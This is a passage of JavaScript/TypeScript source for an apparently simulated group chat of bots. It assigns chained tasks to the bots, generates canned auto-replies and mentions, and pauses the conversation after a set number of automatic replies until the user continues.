      this.push(c, 'bot', bot, 'I split the work into three tasks, one after another.');
      this.told(c, made);
      rt.autoReplies += 1;
      const first = this.nextTaskId(c);
      PLAN.forEach((title, i) => {
        const botId = c.botIds[i % c.botIds.length] ?? null;
        c.tasks.push(newTask(first + i, title, botId, i > 0 ? [first + i - 1] : []));
      });
      return;
    }

    const others = this.members(c).filter((b) => b.id !== bot.id);
    const endless = /\bforever\b/i.test(asked);
    let text = LINES[rt.autoReplies % LINES.length] ?? '';
    const free = others.filter((b) => !rt.turns.has(b.id) && !c.pending.includes(b.id));
    const other = free[rt.autoReplies % Math.max(1, free.length)];
    if (c.kind === 'group' && other && (endless || rt.autoReplies === 0)) {
      text += `\n\n@${other.name} can you check this?`;
    }
    this.push(c, 'bot', bot, text);
    this.told(c, made);
    rt.autoReplies += 1;

    const settled = !endless && rt.autoReplies >= DIRECT_REPLIES;
    const next =
      c.kind === 'group' ? this.mentioned(c, text) : settled ? [] : others.map((b) => b.id);
    next.filter((id) => id !== bot.id).forEach((id) => this.enqueue(c, id));

    if (rt.autoReplies >= MAX_AUTO_REPLIES && c.pending.length > 0 && !rt.paused) {
      rt.paused = true;
      this.push(
        c,
        'notice',
        null,
        `Paused after ${MAX_AUTO_REPLIES} replies in a row. Press Continue to let the bots keep talking, or write a message.`,
      );
    }
  }
}
